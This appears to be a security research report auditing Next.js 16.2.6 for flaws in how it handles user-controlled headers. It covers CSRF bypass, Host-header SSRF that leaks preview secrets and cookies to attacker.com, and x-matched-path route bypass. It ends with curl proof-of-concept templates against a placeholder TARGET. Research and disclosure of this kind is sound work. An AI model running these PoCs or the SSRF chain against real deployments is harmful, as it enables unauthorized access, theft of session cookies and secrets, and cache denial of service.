# Next.js 16.2.6 — User-Controlled Data Vulnerability Research

**SHA:** `ee6e79b1792a4d401ddf2480f40a83549fe8e722`  
**Date:** 2026-06-28  
**Scope:** Full recon of user-controlled data entry points

---

## Attack Surface Map

### Entry Points Surveyed
| Layer | Entry Point | User-Controlled Data |
|-------|------------|----------------------|
| HTTP Router | `router-server.ts` | URL, all headers, body |
| Middleware | `web/adapter.ts` | Request object (headers, body, URL) |
| Route Resolver | `resolve-routes.ts` | Headers, URL path, query string |
| Server Actions | `app-render/action-handler.ts` | `next-action` header, body, origin, cookies |
| Pages API | `api-utils/node/api-resolver.ts` | body, cookies, query params, host header |
| Base Server | `base-server.ts` | `x-forwarded-*` headers |

---

## Internal Header Filter (INTERNAL_HEADERS)

These are stripped from **every incoming request** (unless `NEXT_PRIVATE_TEST_HEADERS` env var is set):

```
x-middleware-rewrite
x-middleware-redirect
x-middleware-set-cookie
x-middleware-skip
x-middleware-override-headers
x-middleware-next
x-now-route-matches
x-matched-path
x-nextjs-data
x-next-resume-state-length
next-resume
```

**NOT filtered — user-controllable:**
- `next-action` ← triggers server action execution (by design)
- `x-action-forwarded` ← **VULNERABILITY** (see Finding #3)
- `x-forwarded-proto` / `x-forwarded-host` / `x-forwarded-for`
- `origin`, `host`, `referer`
- `x-prerender-revalidate`

---

## Findings

---

### FINDING 1 — CSRF Bypass via Absent Origin Header (MEDIUM)

**File:** `packages/next/src/server/app-render/action-handler.ts`

**Code path:**
```typescript
const originHeader = req.headers['origin']
const originHost =
  typeof originHeader === 'string'
    ? originHeader === 'null' ? 'null' : new URL(originHeader).host
    : undefined   // ← undefined when Origin is absent

if (!originHost) {
  // handcrafted request or unsafe browser → ALLOWED, just logs a warning
  warning = 'Missing `origin` header from a forwarded Server Actions request.'
} else if (!host || originHost !== host.value) {
  // mismatch → CSRF abort
}
```

**Impact:** Any non-browser HTTP client (curl, Python, server-side fetch) that omits the `Origin` header can invoke server actions without CSRF validation. The request proceeds after only logging a warning.

**Attack scenario:**
```bash
curl -X POST https://target.com/app-page \
  -H 'next-action: <40-char-action-id-from-bundle>' \
  -H 'content-type: text/plain;charset=UTF-8' \
  -b 'session=<victim-session-cookie>' \
  --data '[]'
# No Origin header → CSRF check skipped → action executes
```

**Preconditions:**
1. Attacker knows a valid action ID (available in the compiled JS bundle)
2. Attacker possesses victim's session cookie (e.g. via XSS or separate leak)
3. Request arrives without `Origin` header

**Note:** Intentional for backward compat ("unsafe browsers"), but creates a meaningful attack surface in apps that assume server actions are browser-only.

---

### FINDING 2 — Host Header SSRF + Secret Exfiltration in ISR Revalidation (HIGH — conditional)

**File:** `packages/next/src/server/api-utils/node/api-resolver.ts`

**Vulnerable code:**
```typescript
async function revalidate(urlPath, opts, req, context) {
  const headers = {
    [PRERENDER_REVALIDATE_HEADER]: context.previewModeId,  // ← SECRET
    ...
  }

  if (context.trustHostHeader || context.dev) {
    allowedRevalidateHeaderKeys.push('cookie')  // ← forwards user cookies!
  }
  if (context.trustHostHeader) {
    allowedRevalidateHeaderKeys.push('x-vercel-protection-bypass')
  }

  for (const key of Object.keys(req.headers)) {
    if (allowedRevalidateHeaderKeys.includes(key)) {
      headers[key] = req.headers[key]  // ← user cookies included
    }
  }

  if (internalRevalidate) {
    return await internalRevalidate({ urlPath, headers, opts })  // safe path
  }

  if (context.trustHostHeader) {
    const res = await fetch(`https://${req.headers.host}${urlPath}`, {
    //                               ^^^^^^^^^^^^^^^^
    //                          USER-CONTROLLED HOST HEADER
      method: 'HEAD',
      headers,
    })
  }
}
```

**Conditions required for exploitation:**
1. `trustHostHeader: true` in next.config.js (default on Vercel, enabled via config in self-hosted proxy setups)
2. `internalRevalidate` is NOT available (serverless/lambda deployments without router-server context)
3. At least one API route calls `res.revalidate(path)`

**Attack:**
```
GET /api/any-route-that-calls-revalidate HTTP/1.1
Host: attacker.com

→ Server fetches: https://attacker.com/<urlPath>
  with headers:
    x-prerender-revalidate: <previewModeId SECRET>
    cookie: <victim's session cookies>
    x-vercel-protection-bypass: <bypass token>
```

**Impact:** Exfiltrates `previewModeId` (the ISR preview secret), session cookies, and Vercel bypass tokens to an attacker-controlled server. The `previewModeId` can be used to enable preview/draft mode and bypass ISR cache.

**Notes:**
- In `next start` (self-hosted), `internalRevalidate` IS available → safe path taken → NOT exploitable
- In serverless/lambda where router-server context isn't wired: exploitable
- Vercel infrastructure may validate Host header at the edge, but custom deployments with `trustHostHeader` won't

---

### FINDING 3 — `x-action-forwarded` Not Filtered → Page Render Skip Manipulation (LOW-MEDIUM)

**File:** `packages/next/src/server/app-render/action-handler.ts`

**Code path (both 16.2.6 and canary):**
```typescript
const actionWasForwarded = Boolean(req.headers['x-action-forwarded'])
// ...
let skipPageRendering = actionWasForwarded  // ← directly set from user header

// When skipPageRendering is true:
// - Action EXECUTES normally
// - But the RSC response OMITS updated page tree
// - Client receives action result but no page re-render data
```

**16.2.6 vs canary difference:**
```typescript
// 16.2.6 (VULNERABLE to forwarding loop):
if (actionId) {
  const forwardedWorker = selectWorkerForForwarding(actionId, page)

// Canary (PATCHED — prevents external header from affecting forwarding):
if (actionId && !actionWasForwarded) {
  const forwardedWorker = selectWorkerForForwarding(actionId, page)
```

**Impact:**
- An external user can set `x-action-forwarded: 1`
- The server action **executes fully** (side effects, DB writes, etc. happen)
- But the RSC flight response **omits** the updated page state
- The client UI is left showing stale data
- In 16.2.6, with multi-worker deployments, setting this header can also potentially prevent correct worker routing

**Attack scenario:** Attacker invokes a server action (e.g. `deleteRecord`) with `x-action-forwarded: 1`. The record is deleted, but since `skipPageRendering = true`, the response doesn't include the updated page. If the attacker is doing this for their own session, they only harm themselves. But combined with CSRF (Finding #1), attacker forces the victim's action to return stale state.

---

### FINDING 4 — `x-forwarded-proto` Trust Without Proxy Enforcement (LOW)

**File:** `packages/next/src/server/base-server.ts`

```typescript
req.headers['x-forwarded-proto'] ??= isHttps ? 'https' : 'http'
```

The `??=` operator means: only set if NOT already set. If user sends `x-forwarded-proto: https`, it persists and is used in URL construction:

**File:** `packages/next/src/server/lib/router-utils/resolve-routes.ts`
```typescript
const protocol =
  (req?.socket as TLSSocket)?.encrypted ||
  req.headers['x-forwarded-proto']?.includes('https')
    ? 'https'
    : 'http'

const initUrl = (config.experimental as any).trustHostHeader
  ? `https://${req.headers.host || 'localhost'}${req.url}`
  : opts.port
    ? `${protocol}://...`
    : req.url || ''
```

**Impact:** If socket is NOT encrypted (plain HTTP server without TLS termination), user-supplied `x-forwarded-proto: https` causes `initUrl` to use `https://`. This affects SSRF URL construction in forwarded action requests.

**Mitigation in place:** The `||` operator means `socket.encrypted` takes precedence when true. Only relevant when plain HTTP is used without a validating proxy.

---

### FINDING 5 — `NEXT_PRIVATE_TEST_HEADERS` Disables All Internal Header Filtering (INFO)

**File:** `packages/next/src/server/lib/router-server.ts`

```typescript
if (!process.env.NEXT_PRIVATE_TEST_HEADERS) {
  filterInternalHeaders(req.headers)
}
```

If this env var is set, ALL internal headers (`x-matched-path`, `x-middleware-rewrite`, etc.) are honored from external requests. This is for testing only but:
- Should never be present in production
- If an attacker achieves environment variable injection, full header bypass is possible

---

### FINDING 6 — `next-action` Header Is User-Controllable (INFO / BY DESIGN)

`next-action` is NOT in INTERNAL_HEADERS. External users can set it to invoke any server action whose 42-char ID they know.

**Protection:** CSRF check (Origin vs Host). But this is bypassable via Finding #1.

**Action IDs are public** — they appear in the compiled JS bundle as part of the client manifest. An attacker can enumerate all valid action IDs by reading the bundle.

---

### FINDING 7 — `x-matched-path` Route Bypass in Serverless/Minimal Mode (HIGH)

**Files:**
- `packages/next/src/server/base-server.ts` (lines 1057–1448)
- `packages/next/src/server/lib/router-server.ts` (line 226–231)
- `packages/next/src/server/lib/server-ipc/utils.ts` (INTERNAL_HEADERS)

**Root cause:**

`x-matched-path` IS in `INTERNAL_HEADERS` and IS stripped by `filterInternalHeaders()`. BUT that filter is called only in `router-server.ts`, which is the request entry point for `next start` (self-hosted). In serverless/minimal mode (Vercel Lambda, custom Lambda with `NEXT_PRIVATE_MINIMAL_MODE=1`), requests bypass `router-server.ts` entirely and go directly to `NextServer` → `base-server.ts`.

```
next start (self-hosted):
  HTTP request → router-server.ts → filterInternalHeaders() ✓ → render worker → base-server.ts

serverless/minimal mode:
  HTTP request → Lambda adapter → NextServer → base-server.ts
                                  ↑ NO filterInternalHeaders() call
```

**Vulnerable code path (base-server.ts `handleRequestImpl`):**
```typescript
// Line 1057–1058 — no prior filter call
const useMatchedPathHeader =
  this.minimalMode && typeof req.headers[MATCHED_PATH_HEADER] === 'string'

// Line 1073–1078 — x-matched-path is the routing source of truth
// "x-matched-path is the source of truth, it tells what page
//  should be rendered because we don't process rewrites in minimalMode"
let { pathname: matchedPath } = new URL(
  fixMojibake(req.headers[MATCHED_PATH_HEADER] as string),
  'http://localhost'
)
// Line 1174 — directly dispatches to the matched route
const match = await this.matchers.match(srcPathname, { i18n: localeAnalysisResult })
```

**Conditions required for exploitation:**
1. `NEXT_PRIVATE_MINIMAL_MODE=1` OR `minimalMode: true` passed at server construction
2. Lambda/serverless deployment without an upstream proxy that strips `x-matched-path`
3. No Vercel edge network in front (Vercel's edge strips this before Lambda)

**Attack:**
```bash
# Attacker sends request to public page but routes to admin page
curl https://TARGET/public-page \
  -H 'x-matched-path: /admin/dashboard'
# Server renders /admin/dashboard regardless of requested URL /public-page
```

**Impact:**
- **Route invocation bypass**: Any page registered in the Next.js router can be rendered regardless of the requested URL
- **Middleware auth bypass**: Middleware (which ran at the edge or not at all in custom Lambda) checked the original URL, not the matched path. The admin page renders without middleware authorization
- **Combined with `x-now-route-matches` forgery** (also in INTERNAL_HEADERS, also unfiltered in this path): Attacker can inject dynamic route params for parameterized routes:
  ```bash
  curl https://TARGET/public \
    -H 'x-matched-path: /users/[id]' \
    -H 'x-now-route-matches: id%3D42'
  # Renders /users/[id] with id=42 params
  ```

**Deployment contexts:**
- Vercel: **NOT exploitable** (edge network strips header before Lambda)
- `next start`: **NOT exploitable** (router-server.ts runs, filter is applied)
- AWS Lambda / GCF / custom serverless with `NEXT_PRIVATE_MINIMAL_MODE=1` and no front-end proxy: **EXPLOITABLE**
- Docker container with `NEXT_PRIVATE_MINIMAL_MODE=1` directly exposed: **EXPLOITABLE**

**Note:** Same filtering gap applies to `x-now-route-matches` (also in INTERNAL_HEADERS, line 49) and `next-resume` (PPR resume state header, also in INTERNAL_HEADERS, line 53) — all bypass the filter in minimal mode.

---

### FINDING 8 — `x-prerender-revalidate` Forgeable → ISR Cache Invalidation + Draft Mode (MEDIUM)

**Files:**
- `packages/next/src/server/api-utils/index.ts` (lines 89–108)
- `packages/next/src/server/async-storage/draft-mode-provider.ts`
- `packages/next/src/lib/constants.ts` (`PRERENDER_REVALIDATE_HEADER = 'x-prerender-revalidate'`)

**Header:** `x-prerender-revalidate` — NOT in `INTERNAL_HEADERS`, reachable from external clients.

**Vulnerable check (api-utils/index.ts):**
```typescript
const previewModeId = headers[PRERENDER_REVALIDATE_HEADER]  // ← user-controlled
const isOnDemandRevalidate = previewModeId === previewProps.previewModeId
// If equal → triggers ISR on-demand revalidation of the requested page
```

**Draft mode via cookie (async-storage/draft-mode-provider.ts):**
```typescript
// Cookie __prerender_bypass set to previewModeId also enables draft mode
cookieValue === previewProps.previewModeId
```

**Attack chain (requires Finding #2 SSRF to get secret first):**
1. Exploit SSRF (Finding #2) to trigger ISR revalidation and capture the outbound request to attacker-controlled server → reads `x-prerender-revalidate: <previewModeId>` from the forwarded headers
2. Now use the leaked `previewModeId`:
   - **Cache DoS**: `curl https://TARGET/any-isr-page -H 'x-prerender-revalidate: <leaked-id>'` → forces all ISR pages to revalidate on every request (cache poisoning / DoS)
   - **Draft mode bypass**: Set cookie `__prerender_bypass=<leaked-id>` → SSG pages now render fresh server-side (bypasses ISR cache, accesses live data)

**Standalone impact (without SSRF):** If `previewModeId` is guessable (not cryptographically random) or leaked via other means, `x-prerender-revalidate` is the unlock header.

**Note:** `x-prerender-revalidate` is intentionally external-facing (apps call `res.revalidate()` from API routes), but the secret it compares against (`previewModeId`) should never be leaked. The SSRF in Finding #2 leaks it.

---

### RULING OUT — i18n Locale Redirect via `accept-language` (FALSE POSITIVE)

**Analysis of `getLocaleRedirect` in `packages/next/src/shared/lib/i18n/get-locale-redirect.ts`:**

- Only triggers for requests to exactly `/` (root path)
- `preferredLocale` derived from `acceptLanguage(headers['accept-language'], i18n.locales)` — constrained to configured locales list, not arbitrary user input
- Redirect target: `/${detectedLocale}` (always same-origin, path only, no hostname injection)
- Domain redirect uses `preferredDomain.domain` from `nextConfig.i18n.domains` (config, not user input)

**Conclusion:** Not exploitable. The `accept-language` header influences which pre-configured locale is selected, but the redirect destination is always within the same origin and to a developer-configured path. No open redirect.

---

## Confirmed Patches (Not Present in 16.2.6 Code)

| CVE | Issue | Status in 16.2.6 |
|-----|-------|-----------------|
| CVE-2025-29927 | `x-middleware-subrequest` middleware bypass | **NOT PRESENT** — header + logic doesn't exist in codebase |

---

## Risk Matrix

| Finding | Severity | Exploitability | Auth Required | Conditions |
|---------|----------|---------------|---------------|------------|
| #1 CSRF via missing Origin | MEDIUM | Easy | No (own session) | Non-browser HTTP client |
| #2 ISR SSRF + secret leak | HIGH | Moderate | No | `trustHostHeader: true` + serverless + API route with `revalidate()` |
| #3 `x-action-forwarded` skip render | LOW-MEDIUM | Easy | No | Multi-worker setup for loop; any setup for stale UI |
| #4 x-forwarded-proto trust | LOW | Easy | No | Plain HTTP server, no validating proxy |
| #5 TEST_HEADERS env bypass | CRITICAL | Hard | Env var injection | Should never appear in production |
| #6 `next-action` publicly reachable | INFO | Easy | No | Action ID must be known |
| #7 `x-matched-path` route bypass in minimal mode | HIGH | Easy | No | `NEXT_PRIVATE_MINIMAL_MODE=1` + no upstream proxy filtering header |
| #8 `x-prerender-revalidate` ISR DoS + draft mode | MEDIUM | Moderate | No | Requires leaked `previewModeId` (via Finding #2 SSRF) |

---

## Research Status

### Completed / Ruled Out
- ✅ **i18n locale redirect via `accept-language`** — FALSE POSITIVE. Redirect target constrained to configured locales; always same-origin. No open redirect.
- ✅ **`x-matched-path` in minimal mode** — CONFIRMED Finding #7 (HIGH). No `filterInternalHeaders` call in serverless path.
- ✅ **`x-prerender-revalidate` forgery** — CONFIRMED Finding #8 (MEDIUM). Header is external-facing, value is a secret; leakable via Finding #2 SSRF.
- ✅ **Path traversal via filesystem.ts** — FALSE POSITIVE. Set-based item lookup prevents traversal; items must exactly match pre-scanned real files.
- ✅ **Dev-mode filesystem fallback** — Lower severity; `fileExists()` called without bounds check but dev mode only.

### Remaining Research Targets

1. **Middleware override header abuse** — `x-middleware-override-headers` in resolve-routes allows middleware to completely replace request headers. Can user-supplied data reach this path externally? (In router-server.ts flow `filterInternalHeaders` strips this; but after middleware runs it emits the header internally — the interaction between user data and middleware output that sets this could be a pivot point.)

2. **`allowedRevalidateHeaderKeys` config poisoning** — If attacker can influence `next.config.js` or supply a header that matches a key in an expanded list, more secrets (e.g., `authorization`) get forwarded in the SSRF.

3. **Action ID enumeration** — Map the pattern for extracting action IDs from the compiled client bundle automatically for PoC 1.

4. **Cache poisoning via RSC headers** — RSC request path (`handleRSCRequest`, base-server.ts line 617) uses specific headers to identify RSC requests. Can user-supplied headers trick the cache key derivation?

5. **PPR resume injection in minimal mode** — `next-resume: 1` (also in INTERNAL_HEADERS, also unfiltered in serverless) triggers PPR postponed state resume when body is treated as postponed state. Impact: malformed PPR state could cause server crash or render error for targeted page.

---

## PoC Templates

### PoC 1 — Invoke Server Action Without Origin (CSRF bypass)
```bash
# 1. Load page, find action ID in bundle
# 2. Send action request without Origin header
curl -X POST https://TARGET/app-page \
  -H 'next-action: <42-char-id>' \
  -H 'content-type: text/plain;charset=UTF-8' \
  -H 'next-url: /app-page' \
  -b 'session_cookie=<value>' \
  -d '[]'
```

### PoC 2 — Host Header SSRF via ISR Revalidate
```bash
# Requires: trustHostHeader: true, serverless mode, API route calls res.revalidate()
curl https://TARGET/api/any-revalidating-route \
  -H 'Host: attacker.com'
# Check attacker.com logs for x-prerender-revalidate header value
```

### PoC 3 — Skip Page Re-render in Action Response
```bash
curl -X POST https://TARGET/app-page \
  -H 'next-action: <42-char-id>' \
  -H 'x-action-forwarded: 1' \
  -H 'content-type: text/plain;charset=UTF-8' \
  -d '["arg1"]'
# Action executes but response omits updated page RSC tree
```

### PoC 4 — Route Bypass via x-matched-path in Minimal Mode (Finding #7)
```bash
# Requires: NEXT_PRIVATE_MINIMAL_MODE=1, no upstream proxy filtering x-matched-path
# Renders /admin/dashboard while requesting /public
curl https://TARGET/public \
  -H 'x-matched-path: /admin/dashboard'

# With dynamic route + param injection (both x-matched-path and x-now-route-matches
# bypass filterInternalHeaders in serverless mode)
curl https://TARGET/public \
  -H 'x-matched-path: /users/[id]' \
  -H 'x-now-route-matches: id%3D42'
# Renders /users/[id] with params { id: '42' }
```

### PoC 5 — ISR Cache Invalidation via x-prerender-revalidate (Finding #8)
```bash
# Step 1: Get previewModeId via SSRF (PoC 2)
# Step 2: Force ISR revalidation on any page
curl https://TARGET/any-isr-page \
  -H 'x-prerender-revalidate: <leaked-previewModeId>'
# Response: x-nextjs-cache: REVALIDATED

# Draft mode bypass (serve fresh instead of cached ISR)
curl https://TARGET/ssg-page \
  -H 'Cookie: __prerender_bypass=<leaked-previewModeId>'
# Returns live server-rendered response, not static cache
```
